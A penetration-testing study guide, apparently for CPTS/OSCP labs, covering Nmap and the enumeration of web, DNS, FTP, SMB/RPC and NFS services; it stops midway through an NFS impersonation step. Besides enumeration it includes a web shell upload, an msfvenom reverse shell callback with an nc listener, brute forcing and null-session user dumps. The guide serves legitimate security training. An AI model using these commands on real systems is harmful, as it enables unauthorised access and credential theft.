# 03a — Enumeration

Enumeration means pulling as much information as possible out of every service you find. The pattern never changes: **Nmap tells you what's open → you run the service-specific tool → whatever you find (users, versions, files, creds) feeds the next step.**

## Contents

- [[#Nmap|Nmap]]
- [[#Web (80 / 443 / 8080 / 8443)|Web — 80 / 443 / 8080 / 8443]]
- [[#DNS (53)|DNS — 53]]
- [[#File Services|File Services]] — [[#FTP (21) / TFTP (69/udp)|FTP / TFTP]] · [[#SMB (445 / 139) + RPC|SMB + RPC]] · [[#NFS (111 / 2049)|NFS]]
- [[#Remote Access|Remote Access]] — [[#SSH (22)|SSH]] · [[#RDP (3389)|RDP]] · [[#WinRM (5985 / 5986)|WinRM]]
- [[#Email (25 / 110 / 143 / 465 / 587 / 993 / 995)|Email]] — [[#SMTP (25 / 465 / 587)|SMTP]] · [[#POP3 / IMAP (110 / 143 / 993 / 995)|POP3 / IMAP]]
- [[#SNMP (161/UDP · traps 162/UDP)|SNMP — 161/udp]]
- [[#LDAP (389 / 636)|LDAP — 389 / 636]]
- [[#Databases|Databases]] — [[#MySQL (3306)|MySQL]] · [[#MSSQL (1433)|MSSQL]] · [[#Redis (6379) / MongoDB (27017)|Redis / MongoDB]]
- [[#Internal Services — Ports You Can Only See From Inside|Internal Services (localhost-only)]]
- [[#Quick Reference — Port → First Step|Quick Reference — Port → First Step]]
- [[#Exam Tips (CPTS / OSCP)|Exam Tips]]

> **Before you start**
> 
> - **Working inside msfconsole?** Most services below have auxiliary-scanner equivalents → [[metasploit_enumeration]]. ⚠️ **OSCP: auxiliary modules count toward the one-machine Metasploit limit** — learn the standalone tools here first.
> - **Web ports open?** Full web methodology → [[web_enumeration]].
> - **Active Directory (88/389/445 together on one host)?** → [[0.3 enumeration]].

> **📚 Sources to keep open**
> 
> - HackTricks — search _"Pentesting <service>"_ (e.g. _Pentesting SMB_, _Pentesting SNMP_) for a per-port checklist: [book.hacktricks.wiki](https://book.hacktricks.wiki/)
> - Nmap reference guide — [nmap.org/book/man.html](https://nmap.org/book/man.html)

> **Wordlist paths:** Kali installs SecLists at `/usr/share/seclists/` (`sudo apt install seclists`). Some HTB/Pwnbox images use `/usr/share/wordlists/seclists/` — check with `ls` and adjust.

---

## Nmap

Full flag reference → [[nmap]]. Run Nmap with `sudo`: as root its default is the fast **SYN scan** (`-sS`); without root it falls back to the slower, noisier **connect scan** (`-sT`).

### Standard Workflow

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# 0. Given a range, not a single IP? Find live hosts first
sudo nmap -sn 10.129.2.0/24 -oA hosts

# 1. Every TCP port — common-port scans miss services on odd ports
sudo nmap -p- --min-rate 1000 -T4 -oA ports <target>
#   pull the open ports into a comma list:
ports=$(grep -oP '\d+/open' ports.gnmap | cut -d/ -f1 | paste -sd,); echo $ports

# 2. Scripts + versions on ONLY those ports
sudo nmap -sC -sV -p $ports -oA services <target>

# 3. UDP top ports — slow, but SNMP/DNS/TFTP live here
sudo nmap -sU --top-ports 100 -oA udp <target>

# 4. Known-vuln check on interesting services (NSE "vuln" category)
sudo nmap -sV --script vuln -p <port> -oA vuln <target>
```

|Flag|Meaning|
|---|---|
|`-sn`|Host discovery only, no port scan|
|`-p-`|All 65,535 ports (`-p 22,80` = list · `-p 1-1000` = range · `--top-ports 10` · `-F` = top 100)|
|`-sC`|Default NSE scripts (safe, informative) — `--script <name>` or `<category>` for others, see [[nmap]]|
|`-sV`|Probe services to identify name + version|
|`-A`|`-sC -sV -O --traceroute` in one — noisier, slower|
|`-oA <name>`|Save normal, grepable and XML output at once — **always do this** (report evidence)|
|`-T4` / `--min-rate`|Speed. `-T5` drops packets on slow links and gives wrong results|

> **Default with no `-p`:** the **top 1,000** TCP ports. That's why `-p-` matters — a service on port 8443 or 50000 won't show up otherwise.

### Reading the Results

Port states (`open` / `closed` / `filtered` / `open|filtered`…), how SYN, connect and UDP scans decide them, spotting a firewall that drops vs rejects, and `--packet-trace` troubleshooting → [[nmap]].

The three you act on:

- **`open`** → enumerate it (sections below).
- **`filtered`** → a firewall is in the way — **not** "nothing there". Work the step-by-step playbook in [[nmap]] §5: packet-trace the port → ACK scan → source port 53 → `ncat --source-port`.
- **`open|filtered`** (mostly UDP) → no reply; rerun with `-sU -sV`, then probe with the service's own tool (`dig` for 53, `onesixtyone` for 161) — also in [[nmap]] §5.
- **`tcpwrapped`** → connection accepted then cut; grab the banner by hand with `ncat` — [[nmap]] §5.

### After Nmap — Known Exploits

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
searchsploit <service> <version>        # e.g. searchsploit vsftpd 2.3.4
searchsploit -x <id>                    # read it in the terminal
searchsploit -m <id>                    # copy it to the current dir — READ before running
```

---

## Web (80 / 443 / 8080 / 8443)

Full methodology (manual checks, vhosts/subdomains, what to look for) → [[web_enumeration]] · flag reference → [[gobuster]] · [[ffuf]].

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# 1. Manual quick wins first
curl -I http://<target>                  # headers: server, language, versions
curl http://<target>/robots.txt          # "disallowed" paths = interesting paths
whatweb http://<target>                  # tech-stack fingerprint

# 2. Vulnerability sweep in the background
nikto -h http://<target>

# 3. Directory/file brute force — pick extensions to match the stack
gobuster dir -u http://<target> \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x php,html,txt,bak,zip,old,conf,env,log,sql \
  -t 50 -o gobuster.txt

# 4. Recursive / deeper when needed
feroxbuster -u http://<target> \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
```

|Stack (from headers/whatweb)|`-x` extensions|
|---|---|
|Linux / Apache / PHP|`php,html,txt,bak,zip,old,conf,env,log,sql`|
|Windows / IIS|`asp,aspx,html,txt,bak,zip,config,old`|
|Java / Tomcat|`jsp,jspx,html,txt,bak,zip,xml,war`|
|Unknown / stuck|add `json,ini,cfg,py,rb,xml` — slower, wider net|

> **Multi-line commands need `\` at the end of each line** — without it the shell runs the first line alone and treats the rest as separate (broken) commands.

---

## DNS (53)

DNS turns names into IPs, and it also lists a domain's mail servers, name servers and other hosts. For you, a DNS server is a **map of the network**: hostnames (`dc1`, `vpn`, `wsus`, `dev`…) and their IPs, often including internal ones you can't otherwise see.

- **53/udp** — normal lookups.
- **53/tcp** — zone transfers (and large answers). **`53/tcp open` is your cue to try a zone transfer.**

|Record|Returns|Why you care|
|---|---|---|
|`A` / `AAAA`|IPv4 / IPv6 address|New targets|
|`CNAME`|Alias → another name|Several names on one host = vhosts|
|`MX`|Mail servers|Mail targets (SMTP/IMAP)|
|`NS`|Name servers for the domain|More DNS servers to query|
|`TXT`|Free text: SPF, verification tokens|SPF lists the org's mail IPs and the cloud services it uses|
|`SOA`|Zone info + admin email (`root.inlanefreight.htb.` = `root@inlanefreight.htb`)|Admin username / email format|
|`PTR`|IP → name (reverse lookup)|Names for IPs you found by scanning|

**`dig` syntax:** `dig <type> <name> @<dns-server>` — always give **`@<target>`**, otherwise you're asking your own resolver, not the target.

#### Step 1 — Find the domain name

You need it before anything else. Sources: Nmap output (SSL certificates, `smb-os-discovery`, `rdp-ntlm-info`), web pages, email addresses, or ask the server itself:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
dig -x <target> @<target>             # PTR: the server's own name (e.g. ns.inlanefreight.htb)
nxc smb <target>                      # (domain:…) in the banner, if SMB is open
```

#### Step 2 — Basic queries

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
dig ns   inlanefreight.htb @<target>      # other name servers → query/transfer from each too
dig soa  inlanefreight.htb @<target>      # admin contact
dig any  inlanefreight.htb @<target>      # everything it's willing to show (not the full zone)
dig mx   inlanefreight.htb @<target>
dig txt  inlanefreight.htb @<target>
dig CH TXT version.bind @<target>          # server software/version (if not hidden)
```

> **Correction to the HTB text:** HTB's version query `dig CH TXT version.bind 10.129.120.85` is missing the `@`. Without it, `dig` treats the IP as a second name to look up and asks **your** resolver. Use `dig CH TXT version.bind @10.129.120.85`.

#### Step 3 — Zone transfer (AXFR) — the big win

A zone transfer is how DNS servers sync their records with each other. If `allow-transfer` is misconfigured (`any`, or a wide subnet), **anyone** can request the **entire zone**: every hostname and IP.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
dig axfr inlanefreight.htb @<target>
```

```
app.inlanefreight.htb.       604800 IN A  10.129.18.15
internal.inlanefreight.htb.  604800 IN A  10.129.1.6     ← a sub-zone: transfer THAT too
mail1.inlanefreight.htb.     604800 IN A  10.129.18.201
```

**Try AXFR on every zone you discover**, and against **every name server** from `dig ns`. Sub-zones often hold the internal hosts:

```bash
dig axfr internal.inlanefreight.htb @<target>
#   dc1.internal.inlanefreight.htb.  A 10.129.34.16    ← domain controllers
#   vpn / ws1 / ws2 / wsus …                           ← internal infrastructure
```

> **Which IP goes after `@`?** Always the **DNS server you're asking** — normally your original target (the host with port 53 open). Only the **zone name** changes (`inlanefreight.htb` → `internal.inlanefreight.htb`). The IPs in the answers (`internal…` → `10.129.1.6`) are just host addresses, not DNS servers — don't send DNS queries to them. The one exception: name servers listed by `dig ns` (e.g. `ns.inlanefreight.htb` → `10.129.34.136`) are DNS servers too, so if one is **reachable and in scope**, repeat the queries with `@` that IP.

`Transfer failed` / `; Transfer failed.` = transfers are restricted for that zone → move to Step 4.

#### Step 4 — Brute-force subdomains (when AXFR fails)

Ask the server for many likely names, one at a time, and keep the ones that resolve.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# dnsenum (also tries AXFR + version first)
dnsenum --dnsserver <target> --enum -p 0 -s 0 -o subdomains.txt \
  -f /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt inlanefreight.htb
#   -p 0 / -s 0 = skip Google scraping (no internet needed)

# Plain bash, no extra tools
for sub in $(cat /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt); do
  ip=$(dig +short $sub.inlanefreight.htb @<target>)
  [ -n "$ip" ] && echo "$sub.inlanefreight.htb $ip"
done | tee subdomains.txt
```

> Start with the **5000** list — the 110000 list takes a long time. Also brute-force **inside** each sub-zone you found (`<word>.internal.inlanefreight.htb`).

**Reverse sweep** — names for every IP in a range:

```bash
dnsrecon -r 10.129.14.0/24 -n <target>      # PTR lookups across the range
```

#### Step 5 — Use what you found

- **Add the names to `/etc/hosts`** — web servers often serve different sites per hostname (vhosts): `echo "10.129.18.15 app.inlanefreight.htb" | sudo tee -a /etc/hosts`
- **Scan new hosts — only if they're in scope.** Zone files often list IPs outside your engagement (cloud, third parties). Check before touching them.
- **`dc1`, `dc2` hostnames** → Active Directory → [[0.3 enumeration]].
- **Names hint at roles:** `vpn`, `mail`, `dev`, `backup`, `wsus`, `jenkins`, `git` are all worth a look.

#### BIND config — what to check on a compromised DNS server

BIND9 is the usual Linux DNS server. Configs live in `/etc/bind/` (`named.conf`, `named.conf.local`, `named.conf.options`). **Zone files** (`/etc/bind/db.<domain>`) contain every record in plain text — read them directly instead of brute-forcing.

|Option|Controls|Risky value|
|---|---|---|
|`allow-transfer`|Who may do a zone transfer|`any` or a wide subnet → AXFR for everyone|
|`allow-query`|Who may ask questions|`any` on an internal server|
|`allow-recursion`|Who may use it to resolve _other_ domains|`any` → open resolver (abused for DDoS amplification)|
|`allow-update`|Who may change records|A leaked `rndc-key` / key file lets you add or change records|

> **Report it:** open zone transfers and open recursion are findings in their own right. Remediation: restrict `allow-transfer` to the secondary name servers' IPs and `allow-recursion` to internal clients.

---

## File Services

### FTP (21) / TFTP (69/udp)

FTP is a **cleartext** file-sharing protocol, and it's often set up carelessly: anonymous access, writable folders, folders shared with a web server. Work through the steps below in order.

#### How FTP works (and why `ls` sometimes hangs)

FTP uses **two connections**:

- **Control channel — TCP 21.** You send commands (`USER`, `LIST`, `RETR`), and the server answers with status codes.
- **Data channel.** The actual file listings and file contents. How it's opened depends on the mode:

|Mode|Who opens the data connection|Through VPN / NAT / firewall|
|---|---|---|
|**Active**|The **server** connects back to you (from its port 20)|Often fails — your firewall/NAT blocks the incoming connection|
|**Passive**|**You** connect to a port the server announces|Usually works|

> **Login works but `ls` or `get` hangs, or you get `425 Can't open data connection`?** That's the data channel failing. Type `passive` in the ftp client to toggle the mode and retry. (`200 PORT command successful. Consider using PASV.` means you're in active mode.)

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 21 <target>                  # add -A for OS detection too
sudo nmap -sV -sC -p 21 <target> --script-trace   # show what the scripts send/receive
ls /usr/share/nmap/scripts/ | grep ftp            # all FTP scripts
```

Reading HTB's output:

```
21/tcp open  ftp     vsftpd 2.0.8 or later
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| drwxrwxrwx    4 ftp  ftp   4096 Sep 16 17:57 Clients [NSE: writeable]
| ftp-syst:
|      Logged in as ftp
|      vsFTPd 3.0.3 - secure, fast, stable
```

- **`ftp-anon`** → anonymous login works, and it lists the root folder. **`[NSE: writeable]`** = you can upload there.
- **`ftp-syst`** runs the FTP `STAT` command. Its version (**vsFTPd 3.0.3**) is more precise than the `-sV` guess (_"2.0.8 or later"_) — use that one for `searchsploit`.

|Script|What it does|
|---|---|
|`ftp-anon`|Anonymous login + root listing (in default `-sC`)|
|`ftp-syst`|Server status and exact version (in default `-sC`)|
|`ftp-brute`|Password brute force — check lockout first|
|`ftp-bounce`|Can the server be used to port-scan other hosts?|
|`ftp-vsftpd-backdoor`|vsFTPd **2.3.4** backdoor — ⚠️ actively exploits it (`exploit` category, not for OSCP)|

#### Step 2 — Grab the banner by hand

The `220` banner often names the software, its version, and sometimes the company.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -nv <target> 21
telnet <target> 21

# FTP over TLS ("FTPS") — needs a TLS-capable client
openssl s_client -connect <target>:21 -starttls ftp    # explicit FTPS on port 21
openssl s_client -connect <target>:990                 # implicit FTPS on port 990
```

> **Read the TLS certificate** in the `openssl` output: the `CN` / subject fields often contain the **hostname**, company name and an admin **email** — new vhosts to add to `/etc/hosts`, and usernames to try.

#### Step 3 — Log in (anonymous first)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
ftp <target>
#   Name: anonymous      Password: (blank, or anything)
#   230 Login successful   ← you're in
```

Useful commands inside the `ftp>` prompt:

|Command|What it does|
|---|---|
|`ls` / `ls -la`|List the current folder (`-la` shows hidden files)|
|`ls -R`|**Recursive** listing — the whole tree at once (works if `ls_recurse_enable=YES`)|
|`cd <dir>` / `pwd`|Move around / where am I|
|`get <file>`|Download one file — quote names with spaces: `get "Important Notes.txt"`|
|`prompt` then `mget *`|Download everything in the folder without a y/n prompt per file|
|`put <file>`|Upload a file from your current local folder|
|`binary`|Binary transfer mode — use for anything that isn't plain text (zips, exes, docx)|
|`passive`|Toggle passive mode (fixes hanging transfers)|
|`status`|Show the client's current settings (mode, type, connection)|
|`debug` / `trace`|Show the raw commands sent (`---> LIST`) — see what's really happening|
|`bye` / `exit`|Quit|

> **Listing shows `ftp ftp` instead of numbers in the owner columns?** The server hides real user/group IDs (`hide_ids=YES`), so you can't tell which local account owns the files.

#### Step 4 — Download everything and read it locally

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
wget -m --no-passive ftp://anonymous:anonymous@<target>
#   creates a folder named after the target IP
#   hangs? drop --no-passive (switches to passive mode)
tree <target>
grep -riE "pass|user|key|secret" <target>/
```

> Mirroring everything is fast for you but **noisy** — on a real test it's an obvious alert ("someone downloaded the whole share"). In labs and exams, do it.

Look for: configs, SSH keys, backups, notes with passwords, and **usernames** (in documents, file metadata, folder names).

#### Step 5 — Test whether you can upload

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
touch testupload.txt
ftp <target>
#   ftp> put testupload.txt
#   226 Transfer complete   ← writable
#   ftp> ls
```

An upload alone isn't code execution. It becomes one when:

- the folder is also served by a **web server** → upload a web shell (next subsection);
- the web app has a **file inclusion (LFI)** bug → include your uploaded file;
- or the FTP **log** can be included through LFI — the username you log in with gets written to the log (log poisoning).

#### FTP status codes worth knowing

|Code|Meaning|
|---|---|
|`220`|Service ready — banner|
|`331`|Username OK, send password|
|`230`|Logged in|
|`530`|Login failed|
|`150`|Opening data connection|
|`226`|Transfer complete|
|`425`|Can't open data connection → toggle `passive`|
|`550`|No permission / file not found|

#### Credentials and FTP

- FTP sends passwords in **cleartext**. Any FTP credentials you find (configs, `.netrc`, FileZilla's `sitemanager.xml`) are probably also used on SSH or other services. Try them everywhere.
- With `local_enable=YES` (the default), **real system accounts** can log in to FTP. A working FTP login usually means a working SSH login too.
- Brute force: `hydra -l <user> -P <wordlist> ftp://<target>` — check lockout/fail2ban first → [[credentials]].

#### vsFTPd config — what to check once you have a shell

vsFTPd is the most common Linux FTP server. Its config is `/etc/vsftpd.conf` (`grep -v "^#" /etc/vsftpd.conf` to hide comments).

|Setting|Why it matters to you|
|---|---|
|`anonymous_enable=YES`|Anonymous login allowed|
|`no_anon_password=YES`|Anonymous isn't even asked for a password|
|`anon_upload_enable=YES` / `anon_mkdir_write_enable=YES`|Anonymous can upload / create folders|
|`write_enable=YES`|Allows write commands at all (`STOR`, `DELE`, `MKD`, rename…) — needed for any upload|
|`anon_root=/path`|Where anonymous users land — is it inside a webroot?|
|`local_enable=YES`|System users can log in with their passwords|
|`chroot_local_user=YES`|Users are locked into their home folder (no browsing `/etc`)|
|`hide_ids=YES`|Listings show `ftp` instead of real UIDs/GIDs|
|`ls_recurse_enable=YES`|`ls -R` works|

> **`/etc/ftpusers` is a deny list**, not an allow list: users named there **cannot** log in to FTP, even with the right password. Those accounts still exist on the system, so they're still valid targets for SSH.

#### TFTP (69/udp)

Trivial FTP: **UDP, no authentication, no directory listing**. Access depends only on file permissions. Found mostly on network gear (routers, switches, IP phones) for config files and firmware.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sU -sV -p 69 --script tftp-enum <target>   # tftp-enum guesses common filenames
tftp <target>
#   tftp> get running-config     # you must know (or guess) the filename
#   tftp> put test.txt           # writable?
#   tftp> status / verbose / quit
```

> No listing means you **guess filenames**: device configs (`running-config`, `startup-config`), PXE boot files (`pxelinux.cfg/default`), or names leaked elsewhere. Router configs often hold password hashes and SNMP community strings.

#### FTP + a Web Server on the Same Box — Upload a Shell

If an FTP directory you can **write** to is also the web server's document root, an uploaded script runs when you browse to it.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -p 21,80 <target>           # FTP + IIS? FTP + Apache?
ftp <target>
#   ftp> ls -la                            # wwwroot / inetpub / htdocs / public_html?
#   ftp> put shell.aspx                    # IIS → ASPX.  Apache/Nginx → PHP
curl http://<target>/shell.aspx?cmd=whoami
```

> **Match the language to the web server:** IIS runs `.aspx`/`.asp`, not PHP. Web-shell code and how to upgrade it to a reverse shell → [[shells]]. If you'd rather upload a reverse shell directly, use a **stageless** payload and catch it with netcat (keeps you off Metasploit — OSCP):
> 
> ```bash
> msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f aspx -o shell.aspx
> nc -lvnp 4444
> ```

### SMB (445 / 139) + RPC

SMB is Windows' file- and printer-sharing protocol. **Samba** is the Linux/Unix implementation, so you'll find SMB on both. It's one of the most valuable services to enumerate: an anonymous (**null**) session can hand you shares, files, usernames and the password policy without any credentials.

|Port|What runs there|
|---|---|
|**445/tcp**|SMB directly over TCP — the modern default|
|**139/tcp**|SMB over NetBIOS (older style; Samba usually offers both)|
|137–138/udp|NetBIOS name and datagram services|
|135/tcp|Windows RPC endpoint mapper (separate from SMB)|

Versions that matter to you: **SMBv1** is obsolete and the target of EternalBlue (MS17-010). **SMB signing "not required"** means the host's authentication can be relayed (an AD attack → [[0.2 breaching]]).

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 139,445 <target>
nxc smb <target>                    # one line: OS, hostname, domain, signing, SMBv1
```

```
445/tcp open  netbios-ssn Samba smbd 4.6.2        ← Samba → Linux host; version → searchsploit
|_nbstat: NetBIOS name: HTB                       ← hostname
| smb2-security-mode:
|_    Message signing enabled but not required    ← relayable (report it)
```

Nmap gives little more than the version here, so **move on to the manual tools quickly**. Two follow-ups:

- **Samba version → `searchsploit samba <version>`.** Example: **SambaCry (CVE-2017-7494)** affects Samba 3.5.0 – 4.6.4 (HTB's 4.6.2 is in that range) and gives remote code execution, but only if you also have a **writable share**.
- **Windows host → EternalBlue check:** `sudo nmap -p 445 --script smb-vuln-ms17-010 <target>`.

#### Step 2 — List the shares (null, then guest)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
smbclient -N -L //<target>                        # -N = no password (null session), -L = list
nxc smb <target> -u '' -p '' --shares             # null session + your READ/WRITE per share
nxc smb <target> -u 'guest' -p '' --shares        # guest account (often works when null doesn't)
smbmap -H <target>                                # alternative permission check
```

```
        Sharename       Type      Comment
        print$          Disk      Printer Drivers     ← default
        home            Disk      INFREIGHT Samba
        dev             Disk      DEVenv
        notes           Disk      CheckIT             ← custom shares = interesting
        IPC$            IPC       IPC Service         ← default (used for RPC, not files)
```

> **Tools disagree — always check by hand.** In HTB's example `smbmap` reported `notes` as **NO ACCESS** while `nxc` showed **READ,WRITE**, and connecting with `smbclient` proved nxc right. Never cross a share off based on one tool.

> **Shares ending in `$`** (`C$`, `ADMIN$`) are hidden admin shares: usable only with administrator credentials. `IPC$` and `print$` are defaults and rarely hold files.

#### Step 3 — Connect, look around, download

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
smbclient -N //<target>/notes                     # null session
smbclient //<target>/notes -U '<user>%<pass>'     # with credentials
```

|`smb: \>` command|What it does|
|---|---|
|`ls` / `cd <dir>`|List / change folder|
|`get <file>`|Download one file (quote names with spaces)|
|`recurse ON` → `prompt OFF` → `mget *`|Download **everything** below the current folder|
|`put <file>`|Upload — **test this** to see if the share is writable|
|`!<cmd>`|Run a command on **your own** machine without disconnecting (`!ls`, `!cat file`)|
|`help`|All commands|

Faster ways to grab and search a whole share:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
smbclient -N //<target>/notes -c 'recurse ON; prompt OFF; mget *'   # one-shot download
smbmap -H <target> -R notes                                       # recursive listing only
nxc smb <target> -u '' -p '' -M spider_plus                       # list every readable file on every share (JSON)

# Mount it, then search it like a local folder
sudo mkdir -p /mnt/smb && sudo mount -t cifs //<target>/notes /mnt/smb -o username=,password=
grep -riE "pass|user|key|secret" /mnt/smb
```

Look for: configs, scripts, backups, password files, KeePass databases, SSH keys, and **writable** shares.

> **A writable share is a foothold candidate:** with SambaCry on old Samba, a `magic script` setting (see the config table below), a share that's also a web folder, or a share where users open files you can replace.

#### Step 4 — RPC: users, groups, policy

`rpcclient` talks to the Windows RPC services that run over SMB (via `IPC$`). A null session often still answers.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
rpcclient -U "" -N <target>
```

|`rpcclient $>` query|Returns|
|---|---|
|`srvinfo`|Server name, OS version, server type|
|`enumdomains`|Domains/workgroups on the server|
|`querydominfo`|Domain name, user count, server role|
|`netshareenumall`|**All** shares including hidden ones, with their **local server paths**|
|`netsharegetinfo <share>`|One share's permissions (ACL)|
|`enumdomusers`|Usernames + **RIDs**|
|`queryuser <RID>`|One user's details — check **Description** (passwords get left there)|
|`querygroup <RID>`|Group name and member count|
|`querydispinfo`|Users with descriptions, all at once|
|`getdompwinfo`|Password policy (minimum length, complexity)|

> **Reading `netsharegetinfo`:** `SID: S-1-1-0` is **Everyone**. `Generic all access` for Everyone means anyone, including you, has full read/write control of that share.

**RID brute force** — if `enumdomusers` is blocked, `queryuser` often still works. Each account has a **RID** (relative ID): `500` = Administrator, `501` = Guest, **`1000+`** = normal users. Ask for every RID in a range and keep the ones that answer:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
for i in $(seq 500 1100); do
  rpcclient -N -U "" <target> -c "queryuser 0x$(printf '%x' $i)" 2>/dev/null \
    | grep -E "User Name|user_rid|group_rid" && echo
done

# Same result, faster tools:
nxc smb <target> -u '' -p '' --rid-brute
samrdump.py <target>
lookupsid.py anonymous@<target> -no-pass | grep SidTypeUser
```

Save every username to `users.txt` — it feeds password spraying and AS-REP roasting later.

#### Step 5 — enum4linux-ng (everything in one run)

Automates most of Steps 2–4: NetBIOS names, SMB dialects + signing, null/random-user sessions, domain info, OS, users, groups, shares and the password policy.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
enum4linux-ng -A <target> -oY e4l.yaml        # Kali: sudo apt install enum4linux-ng
```

Lines to look for in the output:

|Output|Meaning|
|---|---|
|`Server allows session using username '', password ''`|Null session works|
|`Server allows session using username '<random>'`|**Any** username is accepted as guest (`map to guest = bad user`)|
|`SMB 1.0: true`|SMBv1 enabled → check EternalBlue (Windows)|
|`SMB signing required: false`|Relayable|
|`lockout_threshold: None`|**No lockout** → password spraying won't lock accounts|
|`min_pw_length: 5`, `DOMAIN_PASSWORD_COMPLEX: false`|Weak policy → short/simple passwords likely|

> Automated tools sometimes miss or misreport things (see the smbmap example above). Use enum4linux-ng for the overview, then **confirm the important findings** with `smbclient` / `rpcclient`.

#### Once you have credentials

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nxc smb <target> -u <user> -p '<pass>' --shares     # new shares readable?
nxc smb <subnet>/24 -u <user> -p '<pass>'           # where else do they work? (Pwn3d! = local admin)
nxc smb <target> -u <user> -p '<pass>' -M spider_plus
```

`(Pwn3d!)` = local administrator → remote command execution with `psexec.py` / `smbexec.py` → [[0.8 lateral_movement]].

#### Samba config — dangerous settings

You'll see these when you read `/etc/samba/smb.conf` on a compromised host, or find the file in a share. (`grep -v "#\|;" /etc/samba/smb.conf` hides the comments.) Settings under `[global]` apply to every share; each `[sharename]` block can override them.

|Setting|Why it matters to you|
|---|---|
|`guest ok = yes`|Share opens without a password|
|`map to guest = bad user`|Unknown usernames are logged in as guest — any username works|
|`usershare allow guests = yes`|Users' own shares allow guests|
|`browseable = yes`|Share shows up in the share list|
|`read only = no` / `writable = yes`|You can upload/modify files|
|`create mask = 0777` / `directory mask = 0777`|Files you create are world-writable|
|`logon script = …`|Script run when users log in — writable = code runs as them|
|`magic script = …`|Samba **executes** a file with this name when it's closed after upload → writable share = **RCE**|
|`enable privileges = yes`|Honours privileges assigned to specific SIDs|

> **`smbstatus`** (run on the Samba server as root) shows who is connected, from which IP, to which share — useful later to spot active users on a host you control.

### NFS (111 / 2049)

NFS (Network File System) is the Linux/Unix equivalent of SMB: it shares folders over the network so they can be **mounted** as if they were local. You'll find it on Linux servers, NAS boxes and backup hosts.

The key thing to understand: **NFSv3 has no user authentication.** The server checks _which host_ you are (IP/subnet) and then simply trusts the **UID/GID your machine claims**. If a file belongs to UID 1000 and you create a local user with UID 1000, the server treats you as that user. Most NFS attacks come from that.

|Port|Service|
|---|---|
|**111** (TCP/UDP)|`rpcbind` — the RPC "phone book" that tells clients which port each RPC service uses (unrelated to Windows RPC on 135)|
|**2049** (TCP/UDP)|`nfs` itself|
|random high ports|`mountd`, `nlockmgr` — helpers for NFSv2/3 (listed by `rpcinfo`)|

|Version|What changes for you|
|---|---|
|NFSv2 / v3|Trusts client UID/GID → **impersonation works**. Needs rpcbind + mountd|
|NFSv4|Only port 2049. Can use real authentication (Kerberos, `sec=krb5`) — if it does, UID tricks don't work. Many v4 servers still use plain UID trust (`sec=sys`)|

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 111,2049 <target>            # rpcinfo script: every RPC service + port
sudo nmap -sV -p 111,2049 --script "nfs*" <target>  # exports, file listing, disk stats
rpcinfo -p <target>                                # same RPC list without nmap
```

Reading the `nfs*` output:

```
| nfs-showmount:
|_  /mnt/nfs 10.129.14.0/24                       ← export + who may mount it
| nfs-ls: Volume /mnt/nfs
|   access: Read Lookup NoModify NoExtend NoDelete NoExecute   ← what YOU can do
| PERMISSION  UID    GID    SIZE  FILENAME
| rw-r--r--   0      0      1872  id_rsa          ← owned by root (UID 0) — and readable
```

#### Step 2 — List the exports

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
showmount -e <target>
#   Export list for 10.129.14.128:
#   /mnt/nfs 10.129.14.0/24        ← any host in that subnet may mount it
#   /home    *                     ← * = ANY host
```

> **`showmount` returns nothing / errors** on NFSv4-only servers (there's no mountd to ask). Mount the root `/` instead, as in Step 3 — NFSv4 shows every export under it.

#### Step 3 — Mount it and look around

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
mkdir target-NFS
sudo mount -t nfs <target>:/mnt/nfs ./target-NFS -o nolock     # one export
sudo mount -t nfs <target>:/ ./target-NFS -o nolock            # NFSv4: everything at once
#   mount fails? force a version: -o nolock,vers=3   (or vers=4)

tree -a target-NFS
ls -la target-NFS/mnt/nfs        # names
ls -n  target-NFS/mnt/nfs        # numeric UID/GID ← trust THIS one
grep -riE "pass|key|secret" target-NFS 2>/dev/null

# when finished
sudo umount ./target-NFS
```

|Option|Why|
|---|---|
|`-t nfs`|Filesystem type|
|`-o nolock`|Skip NFS file locking (avoids hangs when the lock service isn't reachable)|
|`vers=3` / `vers=4`|Force a protocol version if the default fails|

> **`ls -l` names can lie.** The owner names are looked up in **your** `/etc/passwd`, not the server's: UID 1000 shows as _your_ UID-1000 user. Use `ls -n` and note the **numbers** — that's what you'll impersonate.

Look for: SSH keys, backups, scripts, configs, and whole **home directories** (`/home` exports are common).

#### Step 4 — "Permission denied"? Impersonate the owner's UID

Files you can't read are owned by a UID you aren't. Create a local user with that UID and read them as it:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
ls -n target-NFS/home/                            # e.g. drwx------ 1001 1001 cry0l1t3
sudo useradd -u 1001 -M nfsuser                   # local user with the same UID (no home dir)
